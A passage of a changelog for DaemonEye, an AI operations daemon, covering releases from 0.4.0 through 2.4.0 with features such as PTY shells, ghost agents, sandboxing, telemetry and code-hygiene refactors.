  session '<id>': nothing was saved or loaded` and write nothing under
  `var/sessions/`; before, a load claimed a resume and a save stored an
  empty session.
- **The viewer wraps by chars** — `wrap_words` breaks a token longer than
  the row on char boundaries, so a 30-character CJK token at width 80
  shows once on one row where it showed twice on two, and it budgets
  leading whitespace in chars, as the row is. Panel borders fill by
  display width, not char count.
- **Remote file operations read their result** — remote delete, copy,
  edit, sudo edit and create share one `remote_write_outcome` parser:
  only lines above `__DE_DONE__` count, and a line must start with
  `DE_OK:` or `DE_ERROR:` to be a result, so a failure whose message
  names a `DE_OK:` path is a failure. `edit_file` logs a failed connect
  as `ssh_connect_failed`; a named-host foreground command looks the
  host up once.
- **The events search works** — `search_repository` over events read
  an FTS index that had never returned a hit (the table is contentless,
  so the selected column decoded NULL on every row and every hit was
  dropped). It now queries the whole history as one phrase, adds what the
  tail scan finds that the index did not, returns each line once, and
  masks every result.
- **The ghost gate fails closed** — the foreground gate loads the config
  once per call and refuses a ghost when the config is unreadable,
  naming the parse error, instead of treating it as "sandbox off".
- **Bookkeeping** — the tool-call turn's `ai_turn` event names the model
  that answered; `recall_context` reads the configured `[limits]`, not
  the defaults; the last two `lock().expect` sites are `.unwrap_or_log()`
  and `tests/lock_invariant.rs` holds the invariant; the tool-feedback
  sends, the background close and a failed extraction `add_memory` log
  what they used to drop.
- **One copy where there were several** — one approval-input state
  machine (`read_approval_input_with`) and `prompt_status` in the client
  prompts; one `render_status_bar` for six status bars and one
  `alert_panel` for the approval and credential shells; one alt-screen
  entry for the tail, log and attach viewers; one `shell_tool_regex`,
  one `unknown_shell_error`, a linear `window_text`; `ContainerInfo`'s
  docs describe the sbx sandbox it carries.
- **The test suite** — one `crate::test_home()` fixture replaces eleven
  per-file copies at 154 call sites; `log_event` asserts the HOME lock
  under `cfg(test)`; the one flaky screen test polls a single read.
  `cargo test` passed 20 consecutive runs with no failure. The suite
  grew from 2587 to 2615 tests; the hygiene allowlist is as 2.4.0 left
  it. `FINDINGS.md` holds the 18 findings the executor made on the way,
  each triaged.

Not in this release: the 40 functions over 150 lines on the allowlist,
and the findings pointed at their decomposition (M31 #36, #37, #40, #75,
#78, #79; M32 #3, #8, #9, #13, #14, #18).

## [2.4.0] — 2026-10-28 — M31 Code hygiene

No source file is too long to read in one sitting, and a test keeps it
that way. This release changes no behaviour but one: the client's panel
for four silent tools now closes properly. Everything else is a move,
each verified identical to the text it replaced. The retrospective is in
`docs/dev/milestones/M31-code-hygiene/README.md`.

- **The hygiene gate** — `tests/hygiene.rs` parses every `.rs` file and
  holds the caps: 800 production lines per file, 2000 test lines per
  file, 150 lines per function. `tests/hygiene_allowlist.txt` lists the
  remaining offenders, whose counts may only shrink; a function that
  comes within its cap must leave the list. `src/ai/types/pending.rs`,
  `src/ai/tools/args.rs` and `src/ai/tools/defs.rs` are exempt as flat
  data, one entry per AI tool.
- **Every file within the cap** — 21 production files over 800 lines
  split along their seams into 45 new child modules, among them
  `config/{sandbox,shells,models}.rs`, `daemon/startup.rs`,
  `daemon/server/{sessions,handlers}.rs`, `daemon/stream/{conversation,endings}.rs`,
  `daemon/ghost/{turn,prompt}.rs`, `executor/dispatch_*.rs` (ten tool
  families), `executor/route.rs`, `executor/knowledge/shell_*.rs`,
  `cli/commands/{chat_loop,stream_ask,stream_prompts,slash_session}.rs`,
  `cli/commands/top_{load,text,detail,tui_draw}.rs`,
  `cli/{viewer_layout,tail_view,render_ratatui_draw}.rs`,
  `memory/index/{search,reconcile}.rs`. Every inline test module over the
  cap moved to a sibling `*_tests.rs` (25 of them). The `CLAUDE.md` key-files table
  names each new module.
- **The two 1400-line tool matches are gone** — `execute_tool_call` is 93
  lines that load a snapshot and route each call to its family module;
  `run_conversation_loop`'s 43 tool-event arms are
  `PendingCall::from_tool_event`, so adding a tool touches `pending.rs`,
  not the loop.
- **`ToolFinished` for silent tools** — `read_file`, `get_shell_context`,
  `open_shell` and `spawn_ghost_shell` returned early on some paths and
  never sent `ToolFinished`, leaving the chat client's panel for the call
  open or unlabelled (`get_shell_context` did it on every call from
  outside tmux). Each path now sends it.
- **Findings ledger** — the executor read every line it moved, and
  `FINDINGS.md` holds the 85 suspected bugs, optimisations and smells it
  saw, each triaged; 51 are deferred to a fix milestone.

Not in this release: 40 functions over 150 lines remain on the allowlist,
`run_conversation_loop` and `do_ghost_turn` (775 each) the largest. The
gate forbids them from growing; decomposing them is the next milestone.

## [2.3.0] — 2026-10-25 — M30 Telemetry & dashboard

Every run now leaves one record of which model did what and how well. The
daemon answers "which model handles which run class" from those records,
a daily USD cap stops the spend before the bill does, and `daemoneye top`
shows the live daemon read-only. The retrospective is in
`docs/dev/milestones/M30-telemetry-dashboard/README.md`.

- **Run records** — every finished chat turn, ghost and scheduled run
  appends one `run` event to the dated events log: kind, agent, provider
  and model, status, a computed `failure_class` and whether the model is to
  blame, turns, tool calls and their success rate, parse failures, tokens,
  USD cost, wall clock and tags. Every `ai_cost` event carries the
  `run_id` it belongs to, and chat runs log `turn_started` like ghosts do.
- **`daemoneye scorecard`** — reads the records with the daemon down and
  buckets them by model and `--by kind | agent | tag`, with pass rate,
  tool success, parse failures, turns, wall clock, cost and the
  model-attributable failure rate per row. `--min-runs`, `--since`,
  `--until` and `--json` work as in `daemoneye costs`.
- **`daemoneye profile <model>`** — a model's strengths per bucket and its
  failure classes ranked by count, non-attributable classes marked.
- **Daily cost cap** — `[budget] max_cost_per_day` is checked at every
  model call, the five formerly uncosted side calls included. Over the
  cap, a chat turn is refused with a message naming spend and cap, a
  ghost or scheduled run ends `budget_exceeded` with a true
  `budget_left`, and webhook analysis is skipped and logged. The day ends
  at local midnight. `daemoneye status` shows spend against the cap.
- **`daemoneye top`** — a read-only dashboard. A header names the daemon's
  pid, uptime, model, host and local time. Runs has a SUBJECT column such
  as `disk-full-l4 ← webhook`, Budget draws the day's spend as a bar that
  turns yellow at 80 % and red at 100 %, Shells shows each live shell's
  foreground and last line, and Activity tails the day's events in local
  time with repeated events collapsed to one `×N` row. Runs and Budget sit
  side by side on a wide terminal. Tab, Shift-Tab and `1`–`4` move the
  focus, the arrows scroll the focused panel, `f` resumes the Activity
  tail, and Enter opens a run's detail with its record and turn log.
  `top --once` prints the same panels as text, and `top --once --run <id>`
  prints one run's detail.
- **Shells foreground** — a shell whose waited command has finished now
  reads `shell prompt` instead of `-`.

## [2.2.0] — 2026-10-20 — M29 Post-2.0 fixes

The defects that shipped in 2.0 and 2.1, found in the M27 and M28 live
closes, are fixed and checked live. A session is one thing whether or not
it is resident, the context never names two active panes, bad tool
arguments cannot dodge the budget caps, and the logs stop speaking 1.x.
The retrospective is in `docs/dev/milestones/M29-post-2.0-fixes/README.md`.

- **One session store** — a presence attach (`chat --resume`) makes the
  session resident by loading its history from disk, and the same store
  serves event injection, catch-up briefs and the next turn. An alert that
  arrives after a restart reaches the resumed session, and a resumed
  session answers from its full history. The non-resident detach path is
  gone.
- **One active pane** — inside tmux the context carries at most one
  `[ACTIVE PANE]` line, on the pane the user has focused, and none when
  the focus is the chat's own pane. `get_shell_context` labels the focus
  too, whoever calls it.
- **Catch-up names the alert** — a brief line whose event is a bare tag
  such as `[Webhook Alert]` now carries the alert's own line.
- **Invalid arguments** — a type-mismatch error says whether the parameter
  is `required` or `optional`, and an invalid-arguments call to an
  approval-gated tool counts against the per-turn, per-session and
  per-tool caps.
- **Masker** — the output of the `hostname` command is no longer rewritten
  to `<SSH_HOST>`; `HostName` and `IdentityFile` lines in ssh config still
  are.
- **Results name their shell** — a waited `run_terminal_command` result
  ends `[ran in shell sN]`, after the exit-status line when there is one.
- **Audit log fields** — `command` events carry `wait` and `shell` beside
  the kept `mode` and `pane`; daemon.log says `command approved (waited)`
  / `(wait: false)` / `command denied (waited)` instead of the 1.x
  `foreground command approved`.

## [2.1.0] — 2026-10-18 — M28 Interactive shells

An interactive TUI, with Claude Code as the reference case, now runs inside a
DaemonEye PTY shell. The model can see it, type into it safely, wait on it,
and never poison it with a command meant for a shell prompt. Design of record:
`docs/design/interactive-shells.md`. The retrospective is in
`docs/dev/milestones/M28-interactive-shells/README.md`.

- **See** — new core tool `read_shell_screen`. It returns a shell's rendered
  live screen, masked, with inverse-video runs marked `[SEL: …]`. Optional
  `scrollback`, `lines`, `pattern` and `annotated`. A header names the
  shell's `Foreground`: shell prompt, running, running a TUI, or paused.
- **Never poison** — a bare `run_terminal_command` skips a shell that is
  busy with a TUI and runs in a fresh shell. A command aimed at a busy
  shell with `shell: "<id>"` is refused before any byte is written, and
  the refusal says it is safe to act on.
- **Type safely** — `send_input` sends `\r` for Enter. It also takes named
  `keys` (CSI u for modifier combinations) and bracketed `paste`. Its
  approval panel shows the foreground and a masked screen tail. A ghost
  without `allow_tui_input` is refused.
- **Launch and wait** — `run_terminal_command(interactive: true)` starts a
  TUI without waiting for it or signalling it. Recognised interactive
  commands such as `ssh` start the same way. The approval panel marks a
  launch with `→ interactive`. `read_shell_screen` takes `wait_for` and
  `settle_ms` to wait on the rendered screen, and a screen that never
  settles comes back as a result, not an error.
- **Busy-ness is observed** — the static `interactive` flag on shells is
  gone. A shell counts as busy when it was last seen running something
  (`last_foreground`) or has a command in flight.
- **Argument tolerance** — tool arguments that arrive as strings parse:
  `"false"`, a `keys` string, and `"[]"`. An unknown parameter is named in
  the error.
- **Single-prefix refusals** — refusals start with exactly one `Error: `.
  A capacity refusal names no shell it did not use.

## [2.0.0] — 2026-10-12

DaemonEye no longer needs tmux. Every command the daemon runs goes through
daemon-owned PTY shells, locally or on configured remote hosts. tmux is an
optional, read-only observer. Design of record:
`docs/design/daemoneye-2.0.md`. Milestones M20–M24 and M26–M27 each have a
retrospective in `docs/dev/milestones/M<n>-*/README.md`.

- **Shell engine (M20)** — PTY shells hosted by detached `shell-host`
  processes that survive a daemon restart. Each shell has an asciicast v2
  recording and a vt100 screen model. A marker protocol reports real exit
  codes.
- **Host model & SSH (M21)** — `[hosts.<name>]` remote hosts can be named
  by `open_shell`, `run_terminal_command`, `read_file` and `edit_file`
  (`host?`). Connections run through one SSH ControlMaster per host.
  Host-key, password, passphrase and remote `sudo` prompts are asked in the
  chat and never reach a shell log.
- **Tool surface & context (M22)** — the six pane tools are replaced by shell
  tools: `list_shells`, `read_shell`, `find_in_shells`, `open_shell`,
  `close_shell`, `watch_shell`, `send_input`, plus a deferred `history`
  group. Each tool declares a `Category`. Pane context blocks give way to
  `[HOSTS]` / `[SHELLS]`. The prompt assets and seeded memories were
  rewritten.
- **Client decoupling & shell UX (M23)** — `daemoneye chat` runs in any
  terminal. New commands: `/shells`, `/tail`, `/agents` (attached mode with
  pause, resume and interrupt), `/logs`, `/log`, `/hosts` and `/shell`.
- **Run manager (M24)** — a chat turn, a ghost, a scheduled job and a
  delegated agent are all runs. Each has a turn log, a structured result, a
  briefing and cooperative cancel (`daemoneye stop <run-id>`, `/stop`). A
  finished ghost can be resumed with `daemoneye run resume`. `wait: false`
  replaces `background: true`.
- **Agent isolation on Docker Sandboxes (M26)** — ghost runs, and chat
  `wait: false` commands, run in `sbx` microVMs. Sandboxes have no network by
  default, their egress is audited, and they fail closed. The M18/M19
  `docker run` sandbox is removed.
- **tmux becomes an optional observer (M27)** — the daemon makes no tmux
  write calls, and a test gate rejects any write verb in the source. There is
  no tmux execution backend: `backend = "tmux"` loads with a warning.
  Scheduled jobs run in PTY shells, and the legacy `Command` action is
  refused with a reason. Alerts and ghost events reach chats over a presence
  connection. A chat reconnects after a daemon restart, and its catch-up
  brief arrives on reconnect. A mistyped tool argument returns an error the
  model can correct. New: `daemoneye doctor`.

## [1.0.0] — 2026-09-03

The last tmux-based release. Tagged on the merge of `m19-sandbox-completion`
(which contains M18) into `master`; DaemonEye 2.0 (`docs/design/daemoneye-2.0.md`)
replaces the tmux substrate with daemon-owned PTY shells from here.

- **Milestones M4–M19 shipped under rexyMCP** — context management (M4),
  UX & stability (M5), verification & hygiene (M6), memory search (M7), test
  reliability (M8), operator tooling (M9), residual hygiene (M10), unified
  knowledge index (M11), full-view tmux integration (M12), chat UX (M13), live
  verification (M14), chat reliability (M15), LLM stream robustness (M16),
  transcript view (M17), container-sandboxed agents (M18), sandbox completion
  (M19, phases 09/10/12 carried into 2.0). Each has a retrospective in
  `docs/dev/milestones/M<n>-*/README.md`.
- **Container sandbox** — rootless Docker backend for background commands
  and ghost shells, per-run script staging, proxy-only egress with an
  allowlist and audit, container status in `daemoneye status`, hardening flags.

### M3 — Polish & Maintenance (10 phases, complete 2026-06-28)

Post-M2 debt paydown — correctness/hermeticity bugs, user-facing rough edges, and codebase health — with no behavior regressions.

- **Consistent approval prompt** — the tool, runbook, and `edit_file` approval flows now share one builder and one canonical format/option order: `[Y]es [A]pprove for <label> [N]o`.
- **Cleaner error messages** — the client no longer prints a `{:?}` debug dump of an internal enum on an unexpected daemon reply (now `unexpected reply from daemon (<Kind>)` via an exhaustive `Response::kind()` label); `/session list` and `/prompt` empty-state strings standardized.
- **Ellipsis truncation markers** — silently truncated output (status bar, panels, committed text) now shows an explicit `…` marker; the `/help` text was completed (aliases, document redirect, tool-output cap).
- **Test hermeticity** — every test that mutates `HOME`/env now holds `TEST_HOME_LOCK` and restores `HOME`; the racy `webhook_alert_to_event_log` test was made deterministic. `cargo test` is green across repeated parallel runs.
- **Signature consolidation** — the 7 `TODO(M2): consolidate params into a struct` markers were resolved via borrow/param structs (`AskRequest`/`AskContext`, `ConversationLoopCtx`, and five leaf-function arg structs); all `#[allow(clippy::too_many_arguments)]` suppressions removed, none re-added.
- **Module cohesion** — the `daemon/utils.rs` (1007) and `webhook.rs` (1210) grab-bags were split into cohesive submodule directories (glob re-exports keep every existing path resolving; zero consumer edits).
- **Error hardening** — `memory_prompt.rs` double-lookup → single Entry-API expression; `ai/mod.rs` circuit-breaker lock sites documented as `.unwrap_or_log()` (ERROR-on-poison); `daemon/scheduled.rs` swallowed `notify_tx` sends now `log::debug!` on a dropped receiver.
- **Test coverage** — the four `executor/knowledge/` handler modules (`agents`, `artifacts`, `memory`, `pane`) gained their first unit tests (21 hermetic tests; previously zero coverage).

### M2 — TUI Renderer Overhaul (16 phases, complete 2026-06-27)

Replaced the chat client's DECSTBM scroll-region + absolutely-positioned-chrome rendering with a committed-scrollback + fixed inline-viewport model built on `ratatui`.

- **Chat transcript now commits to native terminal scrollback** (via ratatui `insert_before`) — history is clean and selectable in tmux copy-mode; only the input box + status bar live in a fixed inline viewport at the bottom.
- **Fixed chat-history corruption on tmux window switches** — root cause was a DECSTBM scroll region (`\x1b[…r`) reset on a no-resize pane repaint. The entire DECSTBM scroll-region + absolute-CUP chrome path was deleted; window-switch integrity is verified end-to-end via tmux `capture-pane`.
- **Multi-line input editor** — visible cursor, word-wrap, multi-line editing, and multi-line paste (the input box was previously a single-line buffer with no cursor that submitted a pasted block at its first newline).
- **Two-press ESC / Ctrl+C** interrupts a streaming agent turn (first press warns, second aborts).
- **Recolored committed command-output panels** — blood-red border / deep-yellow title.
- `ratatui` and `crossterm` were the only new dependencies.
- **Internal:** the oversized-file cleanup (code-issue C5) split ten >1000-line files into focused submodule directories — `cli/render` → `cli/markdown`; `cli/input` → `{tty,editor}`; `cli/commands` → `chat`; and `ai/tools`, `daemon/server`, `config`, `daemon/executor/file_ops`, `ai/types`, `daemon/background`, `daemon/executor/knowledge`.

### M1 — Agent Tooling Improvements (11 phases, complete 2026-06-23)

Gave agents full operator agency on both the local daemon host and SSH-connected remote hosts, under one principle: the daemon host stores all managed artifacts; remotes are execution targets, never storage targets.

- **Remote/SSH operator parity** — `read_file` and `edit_file` (all operations) work against a remote SSH/mosh pane as well as the local daemon host. Daemon-host scripts run on a remote host via a **streamed, no-remote-disk** mechanism by default (hex-decoded content piped to the remote interpreter's stdin), materialized to a sudoers-authorized path only when `sudo` is required. Interactive remote script execution streams a daemon-host script into a remote *user* pane.
- **On-demand tool loading** — the `TOOLS` set is split into **core** (rendered into every request) and **deferred** groups; the model pulls a deferred group into the session via a new `load_tools` tool, so rarely-used tool schemas no longer ship on every request. Keeps per-request context small.
- **Security hardening** (interleaved into the phase touching each subsystem) — SSH command escaping; sudoers-path quoting; a strict `[A-Za-z0-9._-]` script-name allowlist; symlink/canonicalization guards so the credential blocklist and `~/.daemoneye/` write-block cannot be bypassed; memory/search namespace ACL enforced server-side from the agent's own config.
- **Foreground completion correctness** — a `DE_EXIT_<pane>` shell-hook latch is the primary local completion signal (more reliable than PID-return); real non-zero exit codes are now surfaced to the AI instead of a fabricated `0`.
- **Pane-targeting & cleanup safety** — the chat pane is excluded from command targets; the stale-pane guard queries tmux directly instead of the ≤2 s-stale cache; a cancelled sudo password prompt sends `C-c` to leave the pane on a clean shell; `watch_pane` cleans up its hook even on task abort.
- **Tool schema & prompt fixes** — JSON-schema `enum` constraints on `edit_file.operation` / `search_repository.kind` / `add_memory.category`; `sre.toml` documents the remote-execution model and approval/ghost rules. Plus an error-suppression audit and a tmux-surface refactor (buffer calls centralized; native `tmux wait-for` at the one daemon-host-local read site).

### Added
- **Named session persistence** — conversation history can now be saved, loaded, and resumed across daemon restarts
  - `/session save [name]` — saves current conversation to `~/.daemoneye/var/sessions/<name>/`
  - `/session tag [name]` — alias for `/session save`
  - `/session load <name>` — resumes a saved session (replaces current history)
  - `/session list` — lists all saved sessions with turn counts and descriptions
  - `/session rename <old> <new>` — renames a saved session
  - `/session delete <name>` — removes a saved session
  - `/session diff [name]` — shows a summary of what changed since last save
  - `daemoneye session import <id> --name <name>` — imports an orphaned ephemeral session log (no daemon required)
  - **Auto-naming**: after `auto_name_turn_threshold` turns (default 10) the AI suggests a short name for the session
  - **`session_origin` tagging**: runbooks, scripts, and memories created during a named session are tagged with `session_origin: "<name>"` in their frontmatter; retroactively backfilled on first save for artifacts created before the session was named
  - New `[sessions]` `config.toml` section: `auto_name_enabled`, `auto_name_turn_threshold`, `load_recent_turns`
- **Configurable tool-call limits** — all previously hardcoded limits are now tunable via `[limits]` in `~/.daemoneye/etc/config.toml`. Defaults are identical to the old constants so no config changes are required for existing users.
  - `per_tool_batch` (default `100`) — max consecutive calls of one non-approval tool per AI turn
  - `total_tool_calls_per_turn` (default `0` = unlimited) — hard cap across all non-approval tools per turn
  - `tool_result_chars` (default `16000`) — max chars of output fed to the AI per tool result
  - `max_history` (default `80`) — message-history ceiling before digest compaction fires
  - `max_turns` (default `0` = unlimited) — max AI turns per interactive chat session
  - `max_tool_calls_per_session` (default `0` = unlimited) — cumulative non-approval tool calls per session
  - `[limits.per_tool]` — per-tool overrides of `per_tool_batch`
  - Setting any value to `0` removes that limit entirely
- **`/limits` slash command** — shows active limits and live session counters (turn count, session tool calls used, history length) without leaving the chat pane
- **`/limits reset`** — zeroes the per-session tool call counter without ending the session
- **`[LIMITS]` in `daemoneye status`** — limits summary now appears alongside uptime, session, and model info
- **Config validation** at daemon startup warns when an approval-gated tool appears in `[limits.per_tool]` (the entry has no effect) or when `max_history = 0` and `digest.narrative_enabled = false` (potential unbounded context growth)
- **Integration test suite** (`tests/integration.rs`) — 10 tests covering IPC `Request`/`Response` round-trips, schedule store persistence, session JSONL and index persistence, event log format and append/read, and minimal/ghost config parsing. Runs in CI alongside the unit suite. Total tests: **596** (586 unit + 10 integration).
- **`docs/ROADMAP.md`** — project review and prioritised roadmap covering refinements (R1–R10), innovations (I1–I16), suggested sequencing, and explicit non-goals.

### Changed
- **CI is now honestly green on a fresh toolchain.** `cargo clippy --no-deps -- -D warnings -A clippy::too_many_arguments` exits 0 and `cargo test --no-run` produces zero warnings. Prior to this release the lint job failed on `clippy::manual-strip`, `collapsible-if`, `collapsible-match`, `empty-line-after-doc-comments`, `needless-borrow`, and `useless-format`; only the GitHub runner's stale rustc cache was hiding it.
- **Logging consolidated** to the `log` crate. The custom `println!`-based `log_event!` / `log_warn!` / `log_fatal!` macros in `src/log.rs` were removed; the four remaining call sites in `scheduler.rs` now use `log::info!`. Single facade across the codebase.
- **Last production `lock().unwrap()` replaced with `unwrap_or_log()`** in `daemon/server.rs` (session history lookup), restoring the project-wide invariant that poisoned locks are recovered with an ERROR log rather than panicking. An audit of all 125 `unwrap()` calls in non-test code confirmed the remaining sites are safe (lazy regex initialisation, validated test inputs).

### Fixed
- 7 clippy errors that broke the lint CI job on rustc 1.95+:
  - `header.rs` — manual prefix stripping replaced with `strip_prefix`
  - `daemon/stream.rs`, `daemon/digest.rs`, `daemon/executor/knowledge.rs` — collapsible `if let` and `match` guards rewritten using let-chain syntax
  - `daemon/server.rs` — empty line after doc comment, needless borrow, redundant field name
  - `cli/commands/mod.rs` — `format!("{}", x)` replaced with `.to_string()`
- 12 compile warnings cleared: 11 unused imports auto-fixed via `cargo fix`; non-snake-case test fn `non_interactive_ssh_tunnel_N` renamed to `_n`.

## [0.9.1]

### Added
- **Structured memory frontmatter** — memory entries now support `summary`, `relates_to`, `created`, `updated`, and `expires` fields alongside the existing `tags` field; `build_frontmatter()` serialises all fields consistently
- **`update_memory` AI tool** — partial field updates without a full read+rewrite cycle; only the supplied fields are changed, all others are preserved; `updated` timestamp is set automatically; `created` timestamp is set once on first write and never overwritten
- **`list_memories` output** now shows `[knowledge] key — summary` when a summary is available
- **`## Available Knowledge` manifest** entries now rendered as `key — summary [tags]` / `key — summary` / `key [tags]` / `key` depending on available metadata
- **Contextual auto-search** (`auto_search_context`) now matches on summary words (≥4 chars) in addition to names and tags, and follows `relates_to` links from matched knowledge memories to include related entries up to the 3-item cap — no direct keyword hit required for related entries to surface
- **Related knowledge hints** (`related_knowledge_hints`) now match on memory summary words in addition to names and tags
- SRE prompt updated with **Memory Frontmatter** guidance: tag synonym examples (`[postgres, postgresql, pg, database]`), summary writing conventions, `relates_to` cross-linking, `expires` for time-bounded facts, and `update_memory` call patterns

---

## [0.9.0]

### Added
- **Ghost Shell architecture convergence** — unified ghost shell execution across webhooks and the scheduler
- `ActionOn::Ghost { runbook }` — scheduled jobs can now invoke a ghost shell instead of a raw command
- `spawn_ghost_shell` AI tool — the foreground AI can delegate a task to an autonomous background ghost
- `schedule_command` gains `ghost_runbook` and `cron` parameters
- `ScheduleKind::Cron` — cron expression scheduling with 5→6 field normalisation via `parse_cron()`
- `daemoneye install-sudoers <script>` — writes a NOPASSWD sudoers rule for pre-vetted scripts
- Concurrency cap: `ghost.max_concurrent_ghosts` in `config.toml` (default 3; 0 = disabled)
- Per-runbook `max_ghost_turns` frontmatter field; daemon-level `ghost.max_ghost_turns` ceiling
- `evaluate_watchdog_response()` shared helper used by both webhooks and scheduled watchdog jobs
- Ghost lifecycle events (`[Ghost Shell Started]`, `[Ghost Shell Completed]`, `[Ghost Shell Failed]`, `[Ghost Shell Skipped]`) injected into all active sessions and written to `events.jsonl`
- `daemoneye status` shows active/launched/completed/failed ghost shell counts and per-type redaction counters

### Fixed
- Ghost shell scheduling deadlock
- `run_with_sudo` policy — sudo is only prepended for scripts explicitly listed in `auto_approve_scripts`
- Ghost script paths resolved to absolute `~/.daemoneye/scripts/` before execution
- Watchdog analysis returning an empty response when the model emits a tool call instead of text
- Ghost session role bug and channel lifecycle issues

### Changed
- `server.rs` split into focused sub-modules: `ghost.rs`, `scheduled.rs`
- `executor.rs` split into focused sub-modules

---

## [0.8.0]

### Added
- **`daemoneye status`** — uptime, PID, provider/model, session count, schedule count, circuit breaker state, and redaction counters (`F1`)
- **Circuit breaker** on AI API calls — opens after 5 consecutive failures, enters half-open after a 60 s cooldown (`F5`)
- **Supervised tasks** — `supervise()` wrapper with exponential backoff (1→30 s cap, resets after 60 s stable) restarts the cache poller, scheduler, session cleanup, and webhook server on crash (`A1`)
- **Catch-up brief** (`N15`) — on re-attach after ≥ 30 s away, the daemon sends a `[Catch-up]` system message summarising background completions, webhook alerts, watchdog results, watch-pane outcomes, and ghost shell events that occurred during detachment
- **Cross-session context** (`N16`) — when ≥ 2 tmux sessions exist, an `[OTHER SESSIONS]` block is appended to the AI context listing each other session's window count, last-activity age, and attached/detached status
- `client-attached` / `client-detached` global tmux hooks — track detach time and history watermark for catch-up brief generation
- `after-new-session` global hook (`N14`) — automatically installs per-session monitoring hooks in any new tmux session without manual reconfiguration
- `[CLIENT VIEWPORT] WxH` context block derived from `client-resized` per-session hook (`N7/N8`)
- `monitor-silence 2` secondary completion signal for local-pane foreground commands (`N9`)
- `retry_in_pane` parameter on `run_terminal_command` (background mode) — re-runs a command in an existing background window via `respawn-pane -k` (`N11`)
- Pane start command (`#{pane_start_command}`) shown in context when it differs from the current command (`N5`)
- `pane_last_activity` annotation on background and session panes: `[active Xs ago]`, `[idle Nm]`, `[idle NhNm]` (`N4`)

### Fixed
- Startup errors that prevented the daemon from initialising are now logged before exit
- Pipe-pane debug message appearing on every Ask turn

---

## [0.7.0]

### Added
- **Dynamic session adoption** — daemon no longer creates a fallback `daemoneye` tmux session; it joins the user's session when `daemoneye chat` connects
- **Pane preference persistence** — target pane resolved client-side and saved to `~/.daemoneye/pane_prefs.json` (keyed by tmux session); eliminates mid-conversation pane-picker prompts
- `target_pane` resolved before connecting and set as `default_target_pane` in `SessionEntry`
- `pane-focus-in` per-session hook (`N1`) — active-pane cache updated instantly on focus change
- `session-window-changed` per-session hook (`N2`) — window topology refreshed immediately on window switch
- `load-buffer` / `save-buffer` approach for local-pane `read_file` — no scrollback cap (`N12`)
- `pipe-pane` log capture (`R1`) — gives the AI access to full output history beyond the tmux scrollback buffer; ANSI colours converted to `[ERROR:]` / `[WARN:]` / `[OK:]` semantic markers
- Copy-mode detection: `| copy mode` shown in `[ACTIVE PANE]` header (`R4`)
- Scroll-position awareness: `| scrolled N lines up` shown in `[ACTIVE PANE]` header (`R3`)
- Zoom guard in `open_chat_pane`: uses `new-window` instead of `split-window -h` when the pane is zoomed (`R7`)
- Synchronized-pane guard: `send_keys` is rejected for panes marked `[synchronized]` (`R6`)
- Pane context reclassified as `[VISIBLE PANE]`, `[BACKGROUND PANE]`, or `[SESSION PANE]`
- `[SESSION TOPOLOGY]` context block listing all windows with pane count and active/zoomed state
- `[SESSION ENVIRONMENT]` context block from a curated allowlist of tmux environment variables
- Window-relative pane index `idx:N in 'window'` shown in all context blocks and the tool-call approval prompt

### Fixed
- Target pane visual highlight (`select-pane -P bg=colour17`) is now applied from `send_keys` until `capture_pane` and removed on denial or after capture; focus is immediately returned to the chat pane after each style change

---

## [0.6.0]

### Added
- **Webhook alert ingestion** — HTTP endpoint on port 9393 (default) accepts alerts from Prometheus Alertmanager, Grafana, and generic JSON sources
- Alert deduplication by fingerprint, sensitive-data masking, and injection into all active AI sessions
- `tmux display-message` overlay shown in all chat panes on alert receipt
- Matching runbook triggers automatic watchdog AI analysis; `GHOST_TRIGGER: YES/NO` on the final line of the watchdog response drives autonomous ghost shell spawning
- Bearer token authentication for the webhook endpoint (optional; defaults to localhost-only binding)
- `GET /health` liveness probe endpoint
- **Ghost Shell (autonomous remediation)** — unattended AI agent spawned in a dedicated `de-incident-*` tmux window when a watchdog analysis returns `GHOST_TRIGGER: YES`
- `GhostManager::start_session()` allocates `de-gs-bg-*` / `de-gs-sj-*` / `de-gs-ir-*` tmux windows
- `GhostPolicy` — per-runbook tool approval rules enforced in `execute_tool_call()`; sudo restricted to scripts in `auto_approve_scripts`
- Runbook `ghost_config` frontmatter: `enabled`, `auto_approve_read_only`, `auto_approve_scripts`, `run_with_sudo`, `ssh_target`
- Ghost shell turn loop with fresh `(ai_tx, ai_rx)` channel per iteration and `timeout_at` guard
- Rate limiting on webhook endpoint

### Fixed
- Background window GC: errors during window kill are logged and surfaced via `SystemMsg`
- Hook registration failures at daemon startup are now logged accurately

---

## [0.5.0]

### Added
- **Knowledge system** — three-tier AI-accessible persistence:
  - *Runbooks* (`~/.daemoneye/runbooks/`) — markdown with TOML frontmatter; `write_runbook` / `read_runbook` / `delete_runbook` / `list_runbooks` tools
  - *Memory* (`~/.daemoneye/memory/{session,knowledge,incidents}/`) — `add_memory` / `read_memory` / `delete_memory` / `list_memories` tools; session memories auto-injected into first AI turn
  - *Search* — `search_repository` tool for keyword grep across runbooks, scripts, memory, and `events.jsonl`
- `read_file` AI tool — paginated daemon-host file read with optional grep filter; sensitive-data masking; path canonicalised; blocked from `~/.daemoneye/`
- `edit_file` AI tool — atomic string replacement; requires user approval; tmp file at `<canonical>.de_tmp`; blocked from `~/.daemoneye/`
- Pattern matching added to `watch_pane`
- `UnpoisonExt` trait (`src/util.rs`) — `unwrap_or_log()` on `LockResult` logs ERROR on poison recovery instead of panicking
- AI tool definitions unified into a single `TOOLS` slice shared by all three backends; Gemini definitions auto-generated via `render_gemini(TOOLS)`

### Fixed
- Memory category validation; empty values rejected in executor
- Masking filter applied to `read_memory` results
- Session memory loading switched to newest-first to prioritise recently active entries
- Interactive foreground commands (`ssh`, `mosh`, `telnet`, `screen`) now return immediately once the remote prompt appears, with `[Interactive session started]` result

---

## [0.4.0]

### Added
- **Background window persistence** — completed background windows persist for the session (cap of 5; oldest evicted); AI can run follow-up commands or `watch_pane` against the same shell via the returned `pane_id`
- `close_background_window` — AI-callable; windows still open 15 minutes after completion are auto-GC'd
- Full pane scrollback archived to `~/.daemoneye/var/log/panes/` without truncation
- **User message redirect at approval prompt** — typing any text instead of Y/N/A aborts the pending tool chain, injects the text as a plain user turn, and re-enters the AI loop for course-correction
- `ToolCallOutcome` enum in `executor.rs` — `Result` / `UserMessage` / `SpawnGhostSession`
- Token budget indicator on chat status bar: `turn N · Xk / Yk tokens · Z% remaining`; colour-coded yellow past 50 %, bold red past 75 %
- `Ctrl+C` once interrupts the running agent; twice within 60 s closes the chat
- Per-type redaction counters tracked in `ai/filter.rs`
- SSH secret patterns added to the masking filter

### Fixed
- `FG_HOOK_COUNTER` provides unique `alert-activity[N]` hook slots for concurrent foreground watchers
